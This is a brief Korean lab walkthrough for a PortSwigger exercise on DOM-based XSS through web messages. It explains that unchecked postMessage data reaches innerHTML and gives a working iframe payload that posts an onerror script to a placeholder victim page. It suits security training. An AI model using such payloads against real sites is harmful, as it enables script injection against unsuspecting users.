# 웹 메시지를 이용한 DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

`postMessage`로 받은 데이터가 innerHTML로 들어간다.

## 풀이

공격 페이지에서 대상 iframe에 메시지 전송.

```
<iframe src="https://VICTIM/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')"></iframe>
```

## 포인트

- origin 검증 없이 메시지를 신뢰하는 것이 원인.
